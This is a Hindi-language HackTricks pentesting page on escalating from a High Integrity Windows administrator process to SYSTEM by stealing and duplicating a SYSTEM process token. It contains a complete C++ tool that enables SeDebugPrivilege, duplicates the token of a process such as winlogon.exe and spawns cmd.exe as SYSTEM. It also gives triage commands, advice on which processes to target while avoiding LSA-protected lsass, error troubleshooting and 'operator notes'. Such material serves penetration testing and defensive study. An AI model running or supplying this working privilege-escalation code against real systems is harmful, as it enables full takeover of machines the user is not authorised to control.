# <span class="translation-source-anchor" id="seimpersonate-from-high-to-system"></span>SeImpersonate से High से System तक

{{#include ../../banners/hacktricks-training.md}}

यह पेज **मैन्युअल** तरीके से **High Integrity एडमिनिस्ट्रेटर प्रोसेस** से **`NT AUTHORITY\SYSTEM`** तक जाने के बारे में है—**एक गैर-संरक्षित SYSTEM प्रोसेस खोलकर, उसका टोकन डुप्लिकेट करके और उस टोकन के साथ एक चाइल्ड प्रोसेस शुरू करके**।

अगर आपके पास केवल **`SeImpersonatePrivilege`** / **`SeAssignPrimaryTokenPrivilege`** है, लेकिन **किसी उपयुक्त SYSTEM प्रोसेस को खोल नहीं सकते**, तो **Potato / named-pipe** तरीका आम तौर पर ज़्यादा भरोसेमंद होता है:

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

अगर आपका उद्देश्य केवल `SYSTEM` तक पहुँचना नहीं, बल्कि **जितने संभव हों उतने विशेषाधिकारों वाला SYSTEM टोकन** पाना है, तो यह भी देखें:

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>त्वरित जाँच

टोकन चुराने की कोशिश करने से पहले, संदर्भ की तुरंत जाँच कर लें:

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege SeAssignPrimaryTokenPrivilege"
```

व्यावहारिक सुझाव:

- **High Integrity** एडमिन टोकन आम तौर पर **`SeDebugPrivilege` सक्षम करने** और कई गैर-संरक्षित SYSTEM प्रोसेस खोलने के लिए पर्याप्त होता है।
- कॉलर के पास **`CreateProcessWithTokenW` के लिए `SeImpersonatePrivilege` होना ज़रूरी है**। अगर यह API `1314` त्रुटि के साथ विफल हो, तो SYSTEM प्राइमरी टोकन डुप्लिकेट करने के बाद `CreateProcessAsUserW` का इस्तेमाल करें।
- आधुनिक Windows पर, **`lsass.exe` अक्सर एक खराब लक्ष्य होता है** , क्योंकि **LSA protection / PPL** , `SeDebugPrivilege` वाले एडमिनिस्ट्रेटर के लिए भी पहुँच रोकता है। इसके बजाय SYSTEM के रूप में चल रहे **`winlogon.exe`**, **`wininit.exe`**, **`services.exe`**, या किसी शुरुआती **`svchost.exe`** को चुनें।
- हर SYSTEM प्रोसेस का टोकन समान रूप से उपयोगी नहीं होता। अगर आपको SYSTEM मिल जाए, लेकिन कुछ विशेषाधिकार गायब दिखें, तो यह मानने के बजाय कि तकनीक काम नहीं कर रही, कोई दूसरा SYSTEM प्रोसेस आज़माएँ।

## <span class="translation-source-anchor" id="pick-the-pid-carefully"></span>PID सावधानी से चुनें

इसे भरोसेमंद तरीके से काम कराने का सबसे आसान तरीका है **ऐसा SYSTEM प्रोसेस चुनना जिसकी DACL वास्तव में Administrators को प्रोसेस की जानकारी देखने और उसका टोकन डुप्लिकेट करने की अनुमति देती हो**।

पहले जाँचने के लिए अच्छे विकल्प:

- `winlogon.exe`
- `wininit.exe`
- `services.exe`
- SYSTEM के रूप में चल रहे कुछ शुरुआती `svchost.exe` इंस्टेंस

आम तौर पर इनसे बचें:

- उन होस्ट पर `lsass.exe` जहाँ **RunAsPPL / LSA protection** सक्षम है
- संरक्षित / सुरक्षा-संवेदनशील प्रोसेस, जो `SeDebugPrivilege` सक्षम करने के बाद भी `Access denied` लौटाते हैं

आप एलिवेटेड रूप से चल रहे **Process Explorer** या **Process Hacker** से संभावित प्रोसेस और उनके टोकन/ACL देख सकते हैं।

### <span class="translation-source-anchor" id="code"></span>कोड

निम्नलिखित कोड [इस access-token लेख](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962) से लिया गया है। यह **एक आर्ग्युमेंट के रूप में प्रोसेस ID लेता है** और उस प्रोसेस के **उपयोगकर्ता के रूप में** कमांड शेल शुरू करता है।<sup>[[3]](#references)</sup>\
High Integrity प्रोसेस में चलाकर आप **System के रूप में चल रहे प्रोसेस का PID दे सकते हैं** (जैसे `winlogon`, `wininit`) और SYSTEM के रूप में `cmd.exe` चला सकते हैं।<sup>[[3]](#references)</sup>

```cpp
impersonateuser.exe 1234
```

```cpp:impersonateuser.cpp
// From https://securitytimes.medium.com/understanding-and-abusing-access-tokens-part-ii-b9069f432962

#include <windows.h>
#include <iostream>
#include <Lmcons.h>
BOOL SetPrivilege(
	HANDLE hToken,          // access token handle
	LPCTSTR lpszPrivilege,  // name of privilege to enable/disable
	BOOL bEnablePrivilege   // to enable or disable privilege
)
{
	TOKEN_PRIVILEGES tp;
	LUID luid;
	if (!LookupPrivilegeValue(
		NULL,            // lookup privilege on local system
		lpszPrivilege,   // privilege to lookup
		&luid))        // receives LUID of privilege
	{
		printf("[-] LookupPrivilegeValue error: %u\n", GetLastError());
		return FALSE;
	}
	tp.PrivilegeCount = 1;
	tp.Privileges[0].Luid = luid;
	if (bEnablePrivilege)
		tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
	else
		tp.Privileges[0].Attributes = 0;
	// Enable the privilege or disable all privileges.
	if (!AdjustTokenPrivileges(
		hToken,
		FALSE,
		&tp,
		sizeof(TOKEN_PRIVILEGES),
		(PTOKEN_PRIVILEGES)NULL,
		(PDWORD)NULL))
	{
		printf("[-] AdjustTokenPrivileges error: %u\n", GetLastError());
		return FALSE;
	}
	if (GetLastError() == ERROR_NOT_ALL_ASSIGNED)
	{
		printf("[-] The token does not have the specified privilege. \n");
		return FALSE;
	}
	return TRUE;
}
std::string get_username()
{
	TCHAR username[UNLEN + 1];
	DWORD username_len = UNLEN + 1;
	GetUserName(username, &username_len);
	std::wstring username_w(username);
	std::string username_s(username_w.begin(), username_w.end());
	return username_s;
}
int main(int argc, char** argv) {
	// Print whoami to compare to thread later
	printf("[+] Current user is: %s\n", (get_username()).c_str());
	// Grab PID from command line argument
	char* pid_c = argv[1];
	DWORD PID_TO_IMPERSONATE = atoi(pid_c);
	// Initialize variables and structures
	HANDLE tokenHandle = NULL;
	HANDLE duplicateTokenHandle = NULL;
	STARTUPINFO startupInfo;
	PROCESS_INFORMATION processInformation;
	ZeroMemory(&startupInfo, sizeof(STARTUPINFO));
	ZeroMemory(&processInformation, sizeof(PROCESS_INFORMATION));
	startupInfo.cb = sizeof(STARTUPINFO);
	// Add SE debug privilege
	HANDLE currentTokenHandle = NULL;
	BOOL getCurrentToken = OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &currentTokenHandle);
	if (SetPrivilege(currentTokenHandle, L"SeDebugPrivilege", TRUE))
	{
		printf("[+] SeDebugPrivilege enabled!\n");
	}
	// Call OpenProcess(), print return code and error code
	HANDLE processHandle = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, true, PID_TO_IMPERSONATE);
	if (GetLastError() == NULL)
		printf("[+] OpenProcess() success!\n");
	else
	{
		printf("[-] OpenProcess() Return Code: %i\n", processHandle);
		printf("[-] OpenProcess() Error: %i\n", GetLastError());
	}
	// Call OpenProcessToken(), print return code and error code
	BOOL getToken = OpenProcessToken(processHandle, MAXIMUM_ALLOWED, &tokenHandle);
	if (GetLastError() == NULL)
		printf("[+] OpenProcessToken() success!\n");
	else
	{
		printf("[-] OpenProcessToken() Return Code: %i\n", getToken);
		printf("[-] OpenProcessToken() Error: %i\n", GetLastError());
	}
	// Impersonate user in a thread
	BOOL impersonateUser = ImpersonateLoggedOnUser(tokenHandle);
	if (GetLastError() == NULL)
	{
		printf("[+] ImpersonatedLoggedOnUser() success!\n");
		printf("[+] Current user is: %s\n", (get_username()).c_str());
		printf("[+] Reverting thread to original user context\n");
		RevertToSelf();
	}
	else
	{
		printf("[-] ImpersonatedLoggedOnUser() Return Code: %i\n", getToken);
		printf("[-] ImpersonatedLoggedOnUser() Error: %i\n", GetLastError());
	}
	// Call DuplicateTokenEx(), print return code and error code
	BOOL duplicateToken = DuplicateTokenEx(tokenHandle, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenPrimary, &duplicateTokenHandle);
	if (GetLastError() == NULL)
		printf("[+] DuplicateTokenEx() success!\n");
	else
	{
		printf("[-] DuplicateTokenEx() Return Code: %i\n", duplicateToken);
		printf("[-] DupicateTokenEx() Error: %i\n", GetLastError());
	}
	// Call CreateProcessWithTokenW(), print return code and error code
	BOOL createProcess = CreateProcessWithTokenW(duplicateTokenHandle, LOGON_WITH_PROFILE, L"C:\\Windows\\System32\\cmd.exe", NULL, 0, NULL, NULL, &startupInfo, &processInformation);
	if (GetLastError() == NULL)
		printf("[+] Process spawned!\n");
	else
	{
		printf("[-] CreateProcessWithTokenW Return Code: %i\n", createProcess);
		printf("[-] CreateProcessWithTokenW Error: %i\n", GetLastError());
	}
	return 0;
}
```

## <span class="translation-source-anchor" id="useful-api--access-right-notes"></span>उपयोगी API / पहुँच-अधिकार संबंधी नोट्स

इस उदाहरण में `MAXIMUM_ALLOWED` का उपयोग किया गया है, लेकिन वास्तविक कार्रवाइयों के लिए यह याद रखना उपयोगी है कि न्यूनतम आवश्यक अनुमतियाँ कौन-सी हैं:

- `OpenProcessToken()` के लिए केवल इतना आवश्यक है कि **प्रोसेस हैंडल** को **`PROCESS_QUERY_LIMITED_INFORMATION`** के साथ खोला गया हो।
- `CreateProcessWithTokenW()` का उपयोग करने के लिए, **प्राइमरी टोकन हैंडल** में **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`** अनुमतियाँ होनी चाहिए।<sup>[[1]](#references)</sup>
- `DuplicateTokenEx()` को **प्राइमरी टोकन** (`TokenPrimary`) बनाना चाहिए, केवल इम्पर्सोनेशन टोकन नहीं।
- अगर आपने पहले ही SYSTEM के रूप में इम्पर्सोनेशन कर लिया है और `CreateProcessWithTokenW()` फिर भी `1314` त्रुटि के साथ विफल होता है, तो इसके बजाय `CreateProcessAsUserW()` आज़माएँ।

इसका मतलब है कि **लक्ष्य प्रोसेस को `PROCESS_ALL_ACCESS` के साथ खोलना आम तौर पर अनावश्यक है और टोकन की जाँच के लिए ज़रूरी अधिकार माँगने की तुलना में अधिक शोर पैदा करता है**।

## <span class="translation-source-anchor" id="error"></span>त्रुटि

कभी-कभी आप System के रूप में इम्पर्सोनेशन करने की कोशिश कर सकते हैं, लेकिन यह काम नहीं करेगा और नीचे जैसा आउटपुट दिखेगा:

```cpp
[+] OpenProcess() success!
[+] OpenProcessToken() success!
[-] ImpersonatedLoggedOnUser() Return Code: 1
[-] ImpersonatedLoggedOnUser() Error: 5
[-] DuplicateTokenEx() Return Code: 0
[-] DupicateTokenEx() Error: 5
[-] CreateProcessWithTokenW Return Code: 0
[-] CreateProcessWithTokenW Error: 1326
```

इसका मतलब है कि भले ही आप High Integrity स्तर पर चल रहे हों, **आपके पास उस लक्ष्य प्रोसेस/टोकन पर पर्याप्त अनुमतियाँ नहीं हैं**।\
आइए **Process Explorer** (या **Process Hacker**) का उपयोग करके `svchost.exe` प्रोसेस पर मौजूदा Administrator अनुमतियाँ जाँचें:

1. `svchost.exe` की कोई प्रोसेस चुनें
2. राइट क्लिक --> Properties
3. "Security" टैब में, नीचे दाईं ओर "Permissions" बटन पर क्लिक करें
4. "Advanced" पर क्लिक करें
5. "Administrators" चुनें और "Edit" पर क्लिक करें
6. "Show advanced permissions" पर क्लिक करें

![कोड - त्रुटि: 6. "Show advanced permissions" पर क्लिक करें](<../../images/image (437).png>)

पिछली छवि में चुनी गई प्रोसेस पर "Administrators" के सभी अधिकार दिखाए गए हैं (जैसा कि `svchost.exe` के मामले में देखा जा सकता है, उनके पास केवल "Query" अधिकार हैं)

देखें कि `winlogon.exe` पर "Administrators" के पास कौन-से अधिकार हैं:

![कोड - त्रुटि: देखें कि winlogon.exe पर "Administrators" के पास कौन-से अधिकार हैं](<../../images/image (1102).png>)

उस प्रोसेस के भीतर "Administrators" "Read Memory" और "Read Permissions" कर सकते हैं, जिससे संभवतः Administrators को इस प्रोसेस द्वारा उपयोग किए गए टोकन का इम्पर्सोनेशन करने की अनुमति मिलती है।

### <span class="translation-source-anchor" id="common-failure-causes"></span>विफलता के सामान्य कारण

- **`OpenProcess()` / `OpenProcessToken()` -> `5 (Access denied)`**: प्रोसेस का DACL आपको रोकता है, या लक्ष्य **संरक्षित/PPL** है। कोई दूसरी SYSTEM प्रोसेस चुनें।
- **`DuplicateTokenEx()` -> `5 (Access denied)`**: आपका टोकन हैंडल पर्याप्त अधिकारों के बिना खोला गया था, या लक्ष्य टोकन का DACL डुप्लिकेशन रोकता है।
- **`CreateProcessWithTokenW()` -> `1314`**: कॉलर के पास अभी **`SeImpersonatePrivilege`** सक्षम नहीं है। पहले इसे सक्षम करने का प्रयास करें या डुप्लिकेट किए गए प्राथमिक टोकन के साथ `CreateProcessAsUserW()` का उपयोग करें।
- **`CreateProcessWithTokenW()` -> `1326`** पिछली विफलताओं के बाद: अक्सर इसका सीधा अर्थ है कि पहले वाला टोकन डुप्लिकेशन/प्रतिरूपण चरण विफल हो गया था, इसलिए चाइल्ड प्रोसेस लॉन्च करने के लिए कोई उपयोगी प्राथमिक टोकन उपलब्ध नहीं है।

## <span class="translation-source-anchor" id="operator-notes"></span>ऑपरेटर के लिए नोट्स

- यह तकनीक तब बहुत काम आती है, जब आप पहले से ही **स्थानीय एडमिन + उच्च इंटेग्रिटी** में हों और कोई सर्विस या नामित-पाइप कोएर्शन चेन शुरू किए बिना SYSTEM तक पहुँचने का तेज़, मैन्युअल तरीका चाहते हों।
- सुरक्षा-कठोर Windows 11 / Server परिवेशों में, **LSA सुरक्षा आम होती जा रही है**, इसलिए ऐसा वर्कफ़्लो जो मानकर चलता है कि `lsass.exe` हमेशा पढ़ा जा सकता है, भरोसेमंद नहीं है। **`winlogon.exe` / `wininit.exe` / `services.exe` आमतौर पर पहले चुनने के लिए बेहतर विकल्प हैं**.<sup>[[2]](#references)</sup>
- अगर आपको उन्नत एडमिन डेस्कटॉप के बजाय **सर्विस अकाउंट** का संदर्भ मिलता है, तो इस पेज की तुलना में **Potato परिवार** आमतौर पर बेहतर विकल्प है।



## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Microsoft: CreateProcessWithTokenW](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [SensePost: LSASS को छुए बिना Active Directory से समझौता करने के लिए Windows टोकन का दुरुपयोग](https://sensepost.com/blog/2022/abusing-windows-tokens-to-compromise-active-directory-without-touching-lsass/)
- [3] [प्रोसेस टोकन को समझना और उनका दुरुपयोग — भाग II](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962)

{{#include ../../banners/hacktricks-training.md}}
